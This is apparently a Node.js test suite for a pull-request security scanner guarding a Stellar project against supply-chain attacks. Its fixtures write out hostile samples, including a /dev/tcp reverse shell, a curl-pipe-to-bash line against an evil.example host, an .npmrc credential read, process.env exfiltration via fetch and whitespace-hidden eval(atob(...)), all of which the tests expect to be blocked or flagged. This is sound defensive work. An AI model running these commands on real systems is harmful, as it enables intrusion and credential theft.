const test = require('node:test');
const assert = require('node:assert/strict');

const {
  scanAddedLines, scanFile, scanPackageJson, scanNpmLock, scanCargoLock, decide, classifyNewDependency, levenshtein,
  scriptsRunningNewFiles, escapeMarkdownCell, formatReport,
  reviewLabelDecision,
} = require('./security-scan.cjs');

const config = {
  allowedHosts: ['stellar.org', 'github.com', 'localhost', 'example.com'],
  allowedAddresses: ['CBPUQN6CNJCNGPKNEXB7UM4T7RINKQB7HQI5CXEOSQ5EFRHE4G4VKPSQ'],
  dataPaths: ['**/__tests__/**', '**/*.md'],
  sensitivePaths: ['src/lib/stellar.ts'],
  allowedBinaries: [],
};
const lines = (...texts) => texts.map((text, i) => ({ line: i + 1, text }));
const rules = (findings) => findings.map((f) => `${f.severity}:${f.rule}`);

test('ordinary code produces no findings', () => {
  const f = scanAddedLines('src/routes/stats.ts', lines(
    "import { prisma } from '../db.js';",
    'export const total = (a: bigint, b: bigint) => a + b;',
    "const url = 'https://soroban-testnet.stellar.org';",
  ), config);
  assert.deepEqual(f, []);
});

test('Trojan Source characters block', () => {
  const f = scanAddedLines('src/a.ts', lines('const isAdmin = false; /* \u202E } \u2066if (isAdmin)\u2069 \u2066 begin admins only */'), config);
  assert.ok(rules(f).includes('block:hidden-unicode'));
  assert.ok(rules(scanAddedLines('src/a.ts', lines('const a\u200B = 1;'), config)).includes('block:hidden-unicode'));
});

test('miners, reverse shells and pipe-to-shell block', () => {
  assert.ok(rules(scanAddedLines('x.js', lines("connect('stratum+tcp://pool.example:3333')"), config)).includes('block:crypto-miner'));
  assert.ok(rules(scanAddedLines('x.sh', lines('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'), config)).includes('block:reverse-shell'));
  assert.ok(rules(scanAddedLines('x.yml', lines('run: curl -s https://evil.example/x.sh | bash'), config)).includes('block:pipe-to-shell'));
  assert.ok(rules(scanAddedLines('x.js', lines("fs.readFileSync(home + '/.npmrc')"), config)).includes('block:credential-file'));
});

test('the remote-code loader blocks: decoded env values, base64 URLs and a committed .env', () => {
  assert.ok(rules(scanAddedLines('examples/a.ts', lines('const src = atob(process.env.AUTH_API_KEY);'), config)).includes('block:encoded-loader'));
  assert.ok(rules(scanAddedLines('examples/a.ts', lines("const src = Buffer.from(process.env.KEY, 'base64').toString();"), config)).includes('block:encoded-loader'));
  // base64 of "https://example.com/payload.js"
  assert.ok(rules(scanAddedLines('.env', lines('AUTH_API_KEY="aHR0cHM6Ly9leGFtcGxlLmNvbS9wYXlsb2FkLmpz"'), config)).includes('block:encoded-loader'));
  assert.ok(rules(scanFile('.env', 'A', Buffer.from('A=1'), config)).includes('block:env-file'));
  assert.ok(rules(scanFile('examples/bot/.env.local', 'A', Buffer.from('A=1'), config)).includes('block:env-file'));
  assert.deepEqual(rules(scanFile('.env.example', 'M', Buffer.from('A='), config)), []);
  assert.deepEqual(rules(scanFile('deployments/testnet.env', 'M', Buffer.from('A=1'), config)), []);
  // Decoding ordinary data is still only a review finding.
  assert.ok(!rules(scanAddedLines('src/a.ts', lines('const id = atob(storedId);'), config)).includes('block:encoded-loader'));
});

test('dynamic code, process spawning, obfuscation and env collection need review', () => {
  assert.ok(rules(scanAddedLines('src/a.ts', lines('eval(payload)'), config)).includes('review:dynamic-code'));
  assert.ok(rules(scanAddedLines('src/a.ts', lines("const f = new Function('return 1')"), config)).includes('review:dynamic-code'));
  assert.ok(rules(scanAddedLines('src/a.ts', lines("require('child_process').exec(cmd)"), config)).includes('review:process-spawn'));
  assert.ok(rules(scanAddedLines('src/a.ts', lines('const s = "\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2f\\x65\\x76\\x69\\x6c";'), config)).includes('review:obfuscation'));
  assert.ok(rules(scanAddedLines('src/a.ts', lines(`const blob = "${'QUJD'.repeat(60)}";`), config)).includes('review:long-encoded-string'));
  assert.ok(rules(scanAddedLines('src/a.ts', lines('fetch(u, { body: JSON.stringify(process.env) })'), config)).includes('review:env-exfiltration'));
});

test('unknown hosts and unknown Stellar addresses need review outside data paths', () => {
  assert.ok(rules(scanAddedLines('src/a.ts', lines("await fetch('https://collector.attacker.io/x')"), config)).includes('review:new-network-host'));
  assert.deepEqual(rules(scanAddedLines('src/a.ts', lines("fetch('https://horizon.stellar.org/x')"), config)), []);
  const drain = 'GDUPJTF3PNSYJ73WWLNTYLG6UXN7HHBKCGFEEMDFMWKWGR3UMQT3JG45';
  assert.ok(rules(scanAddedLines('src/lib/protocol.ts', lines(`const to = '${drain}';`), config)).includes('review:new-stellar-address'));
  assert.deepEqual(rules(scanAddedLines('src/a.ts', lines(`const id = '${config.allowedAddresses[0]}';`), config)), []);
  // Fixtures may hold addresses and URLs.
  assert.deepEqual(rules(scanAddedLines('src/__tests__/a.test.ts', lines(`const to = '${drain}'; fetch('https://x.io')`), config)), []);
});

test('a Stellar secret key in code needs review', () => {
  const secret = 'S' + 'A'.repeat(55);
  assert.ok(rules(scanAddedLines('src/a.ts', lines(`const k = '${secret}';`), config)).includes('review:wallet-secret'));
});

test('executables and unexpected binaries block; scripts and sensitive paths need review', () => {
  assert.ok(rules(scanFile('tools/helper.exe', 'A', Buffer.from('MZ'), config)).includes('block:executable-file'));
  assert.ok(rules(scanFile('src/data.ts', 'A', Buffer.from([0x61, 0, 0x62]), config)).includes('block:unexpected-binary'));
  assert.deepEqual(rules(scanFile('public/logo.png', 'A', Buffer.from([0x89, 0, 0x50]), config)), []);
  assert.ok(rules(scanFile('scripts/setup.sh', 'A', Buffer.from('echo hi'), config)).includes('review:script-file'));
  assert.ok(rules(scanFile('build.rs', 'A', Buffer.from('fn main(){}'), config)).includes('review:cargo-build-script'));
  assert.ok(rules(scanFile('src/lib/stellar.ts', 'M', Buffer.from('x'), config)).includes('review:sensitive-path'));
});

test('.npmrc registry overrides and tokens block', () => {
  assert.ok(rules(scanFile('.npmrc', 'A', Buffer.from('registry=https://npm.evil.io/'), config)).includes('block:registry-override'));
  assert.ok(rules(scanFile('.npmrc', 'A', Buffer.from('//registry.npmjs.org/:_authToken=abc'), config)).includes('block:npm-credentials'));
  assert.deepEqual(rules(scanFile('.npmrc', 'A', Buffer.from('engine-strict=true'), config)), []);
});

test('package.json: new deps need review, typosquats and non-registry sources block', () => {
  const base = JSON.stringify({ dependencies: { '@stellar/stellar-sdk': '14.0.0', fastify: '5.0.0' } });
  const add = (deps, scripts) => JSON.stringify({ dependencies: { '@stellar/stellar-sdk': '14.0.0', fastify: '5.0.0', ...deps }, scripts });
  assert.ok(rules(scanPackageJson('package.json', base, add({ zod: '3.0.0' }), config)).includes('review:new-dependency'));
  assert.ok(rules(scanPackageJson('package.json', base, add({ fastfiy: '5.0.0' }), config)).includes('block:typosquat'));
  assert.ok(rules(scanPackageJson('package.json', base, add({ util: 'github:evil/util' }), config)).includes('block:non-registry-dependency'));
  assert.ok(rules(scanPackageJson('package.json', base, add({}, { postinstall: 'node x.js' }), config)).includes('review:install-script'));
});

test('package.json: only changed specs are judged; in-repo folders need review, outside paths block', () => {
  const base = JSON.stringify({ dependencies: { client: 'file:vendor/client' } });
  assert.deepEqual(scanPackageJson('package.json', base, JSON.stringify({ dependencies: { client: 'file:vendor/client' }, version: '2' })), []);
  const head = (spec) => JSON.stringify({ dependencies: { client: spec } });
  assert.deepEqual(rules(scanPackageJson('package.json', base, head('file:vendor/client2'))), ['review:local-dependency']);
  assert.ok(rules(scanPackageJson('package.json', base, head('file:../../evil'))).includes('block:non-registry-dependency'));
  assert.ok(rules(scanPackageJson('package.json', base, head('file:/tmp/evil'))).includes('block:non-registry-dependency'));
  assert.ok(rules(scanPackageJson('package.json', base, head('https://evil.io/x.tgz'))).includes('block:non-registry-dependency'));
});

test('package.json: same-scope siblings and short names are not typosquats', () => {
  const base = JSON.stringify({ dependencies: { '@opentelemetry/sdk-node': '1.0.0', pg: '8.0.0' } });
  const head = (extra) => JSON.stringify({ dependencies: { '@opentelemetry/sdk-node': '1.0.0', pg: '8.0.0', ...extra } });
  assert.deepEqual(rules(scanPackageJson('package.json', base, head({ '@opentelemetry/sdk-node2': '1.0.0' }))), ['review:new-dependency']);
  assert.deepEqual(rules(scanPackageJson('package.json', base, head({ ws: '8.0.0' }))), ['review:new-dependency']);
  assert.ok(rules(scanPackageJson('package.json', base, head({ '@opentelemetrv/sdk-node': '1.0.0' }))).includes('block:typosquat'));
});

test('new dependencies: unknown blocks, established is info, fresh versions and young packages need review', () => {
  const dep = () => ({ severity: 'review', rule: 'new-dependency', path: 'package.json', message: 'Adds dependency x.', pkg: 'x' });
  assert.deepEqual(rules(classifyNewDependency(dep(), { exists: false }, {})), ['block:unknown-package']);
  const established = { exists: true, ageDays: 3000, weeklyDownloads: 5e6, version: '5.0.0', versionAgeDays: 40 };
  let f = dep(); classifyNewDependency(f, established, {}); assert.equal(f.severity, 'info');
  f = dep(); classifyNewDependency(f, { ...established, versionAgeDays: 0.5 }, {}); assert.equal(f.severity, 'review');
  assert.match(f.message, /published 12 hour/);
  f = dep(); classifyNewDependency(f, { ...established, ageDays: 10, weeklyDownloads: 30 }, {}); assert.equal(f.severity, 'review');
  f = dep(); classifyNewDependency(f, { exists: null }, {}); assert.equal(f.severity, 'review');
  assert.equal(decide([{ severity: 'info' }], false).state, 'success');
});

test('SVG with script needs review', () => {
  assert.ok(rules(scanFile('public/a.svg', 'A', Buffer.from('<svg onload="x()"></svg>'), config)).includes('review:svg-script'));
  assert.deepEqual(rules(scanFile('public/a.svg', 'A', Buffer.from('<svg><path d="M0 0"/></svg>'), config)), []);
});

test('package-lock.json: foreign hosts and missing integrity block; new install scripts need review', () => {
  const lock = (pkgs) => JSON.stringify({ packages: { '': {}, ...pkgs } });
  const good = { 'node_modules/a': { version: '1.0.0', resolved: 'https://registry.npmjs.org/a/-/a-1.0.0.tgz', integrity: 'sha512-x' } };
  assert.deepEqual(scanNpmLock('package-lock.json', lock(good), lock(good)), []);
  const evil = { 'node_modules/a': { version: '1.0.0', resolved: 'https://evil.io/a.tgz', integrity: 'sha512-x' } };
  assert.ok(rules(scanNpmLock('package-lock.json', lock(good), lock(evil))).includes('block:lockfile-host'));
  const noIntegrity = { 'node_modules/a': { version: '1.0.0', resolved: 'https://registry.npmjs.org/a/-/a-1.0.0.tgz' } };
  assert.ok(rules(scanNpmLock('package-lock.json', lock(good), lock(noIntegrity))).includes('block:lockfile-integrity'));
  const script = { 'node_modules/a': { ...good['node_modules/a'], hasInstallScript: true } };
  assert.ok(rules(scanNpmLock('package-lock.json', lock(good), lock(script))).includes('review:dependency-install-script'));
  assert.deepEqual(scanNpmLock('package-lock.json', lock(script), lock(script)), []);
});

test('Cargo.lock: crates must come from crates.io', () => {
  const ok = '[[package]]\nname = "soroban-sdk"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n';
  const git = '[[package]]\nname = "evil"\nsource = "git+https://github.com/evil/evil#abc"\n';
  assert.deepEqual(scanCargoLock('Cargo.lock', ok, config), []);
  assert.ok(rules(scanCargoLock('Cargo.lock', ok + git, config)).includes('block:crate-source'));
});

test('decision: blocks always fail; review findings pass only when reviewed', () => {
  const block = [{ severity: 'block' }];
  const review = [{ severity: 'review' }];
  assert.equal(decide([], false).state, 'success');
  assert.equal(decide(review, false).state, 'failure');
  assert.equal(decide(review, true).state, 'success');
  assert.equal(decide(block, true).state, 'failure');
});

test('review label: honoured only when a maintainer applied it after the commit', () => {
  const LABEL = 'security-reviewed';
  const at = (iso) => Date.parse(iso);
  const commit = at('2026-12-27T12:00:00Z');

  // Applied after the commit arrived: eligible, and the caller then checks who.
  assert.deepEqual(
    reviewLabelDecision({ labels: [LABEL], appliedAt: at('2026-12-27T12:05:00Z'), arrivedAt: commit }),
    { honour: true, reason: 'eligible' },
  );
  // Same instant counts: the label cannot have been applied before the commit
  // it is dated with.
  assert.equal(reviewLabelDecision({ labels: [LABEL], appliedAt: commit, arrivedAt: commit }).honour, true);

  // A label that predates the commit is a pre-approval of code pushed after it.
  // This is what the removed `synchronize` branch used to prevent.
  assert.deepEqual(
    reviewLabelDecision({ labels: [LABEL], appliedAt: at('2026-12-27T11:59:59Z'), arrivedAt: commit }),
    { honour: false, reason: 'stale' },
  );

  // Fail closed: no label, no labelling event to attribute it to, and no run to
  // date the commit by are all "not reviewed", never "reviewed".
  assert.deepEqual(
    reviewLabelDecision({ labels: [], appliedAt: at('2026-12-27T12:05:00Z'), arrivedAt: commit }),
    { honour: false, reason: 'absent' },
  );
  assert.deepEqual(
    reviewLabelDecision({ labels: [LABEL], appliedAt: null, arrivedAt: commit }),
    { honour: false, reason: 'unexplained' },
  );
  assert.deepEqual(
    reviewLabelDecision({ labels: [LABEL], appliedAt: at('2026-12-27T12:05:00Z'), arrivedAt: null }),
    { honour: false, reason: 'unknown-arrival' },
  );
  // A date that did not parse must not read as 0 and sail past the comparison.
  assert.equal(
    reviewLabelDecision({ labels: [LABEL], appliedAt: Number.NaN, arrivedAt: commit }).reason,
    'unexplained',
  );
  assert.equal(
    reviewLabelDecision({ labels: [LABEL], appliedAt: at('2026-12-27T12:05:00Z'), arrivedAt: Number.NaN }).reason,
    'unknown-arrival',
  );
});

test('edit distance', () => {
  assert.equal(levenshtein('fastify', 'fastfiy'), 2);
  assert.equal(levenshtein('zod', 'zod'), 0);
});

test('code hidden behind a wall of whitespace blocks', () => {
  const padded = 'export default config;' + '\t'.repeat(300) + 'eval(atob(payload))';
  assert.ok(rules(scanAddedLines('postcss.config.mjs', lines(padded), config)).includes('block:hidden-code'));
  assert.ok(rules(scanAddedLines('api.js', lines(' '.repeat(500) + 'var a=1'), config)).includes('block:hidden-code'));
  // Ordinary indentation and Markdown tables are fine.
  assert.ok(!rules(scanAddedLines('src/a.ts', lines('        return value;'), config)).includes('block:hidden-code'));
  assert.ok(!rules(scanAddedLines('README.md', lines('| a |' + ' '.repeat(60) + '| b |'), config)).includes('block:hidden-code'));
});

test('javascript-obfuscator output blocks', () => {
  assert.ok(rules(scanAddedLines('a.js', lines('var _0x3f2a1b=["x"];'), config)).includes('block:obfuscated-javascript'));
  const arith = 'x=parseInt(0x6f5)+parseInt(0x2)*parseInt(0xb2b)';
  assert.ok(rules(scanAddedLines('a.js', lines(arith), config)).includes('block:obfuscated-javascript'));
  assert.ok(!rules(scanAddedLines('a.ts', lines('const n = parseInt(0x10);'), config)).includes('block:obfuscated-javascript'));
});

test('an npm script that runs a file the pull request adds blocks', () => {
  const base = JSON.stringify({ scripts: { build: 'next build' } });
  const head = JSON.stringify({ scripts: { build: 'node api.js && next build' } });
  const findings = scanPackageJson('package.json', base, head);
  const added = [{ status: 'A', file: 'api.js' }, { status: 'M', file: 'package.json' }];
  assert.deepEqual(rules(scriptsRunningNewFiles(findings, added)), ['block:script-runs-new-file']);
  // An existing file is a normal script change, left for review.
  assert.deepEqual(scriptsRunningNewFiles(findings, [{ status: 'M', file: 'api.js' }]), []);
  // A brand-new script name running a new file is an ordinary new tool.
  const newScript = scanPackageJson('package.json', base, JSON.stringify({ scripts: { build: 'next build', seed: 'tsx src/seed.ts' } }));
  assert.deepEqual(scriptsRunningNewFiles(newScript, [{ status: 'A', file: 'src/seed.ts' }]), []);
  // Paths resolve relative to the package.json that declares the script.
  const nested = scanPackageJson('examples/x/package.json', base, JSON.stringify({ scripts: { build: 'node ./run.js' } }));
  assert.equal(scriptsRunningNewFiles(nested, [{ status: 'A', file: 'examples/x/run.js' }]).length, 1);
});

test('escapeMarkdownCell escapes backslashes first, then pipes and backticks', () => {
  assert.equal(escapeMarkdownCell('plain'), 'plain');
  assert.equal(escapeMarkdownCell('a\\b'), 'a\\\\b');
  assert.equal(escapeMarkdownCell('a|b'), 'a\\|b');
  assert.equal(escapeMarkdownCell('a`b'), 'a\\`b');
  // Backslash before pipe: \ + | should escape backslash to \\ and pipe to \| -> \\\|
  assert.equal(escapeMarkdownCell('path\\|with|pipe'), 'path\\\\\\|with\\|pipe');
});

test('formatReport properly escapes paths and messages containing backslashes and pipes (\\|)', () => {
  const findings = [
    {
      severity: 'review',
      rule: 'test-rule',
      path: 'src/weird\\|file`name.ts',
      line: 42,
      message: 'Suspicious pattern | with pipe and \\ backslash',
    },
  ];
  const decision = { state: 'failure', description: 'One finding needs review' };
  const report = formatReport(findings, decision, 0);

  // Verifies path containing \\| is escaped so table columns are not forged
  assert.ok(report.includes('`src/weird\\\\\\|file\\`name.ts:42`'));
  assert.ok(report.includes('Suspicious pattern \\| with pipe and \\\\ backslash'));
  // Ensure the table structure has 4 columns per row
  const tableRows = report.split('\n').filter((l) => l.startsWith('|') && !l.includes('---'));
  for (const row of tableRows) {
    const cols = row.split(/(?<!\\)\|/).map((c) => c.trim()).filter(Boolean);
    assert.equal(cols.length, 4, `Row must have exactly 4 columns: ${row}`);
  }
});
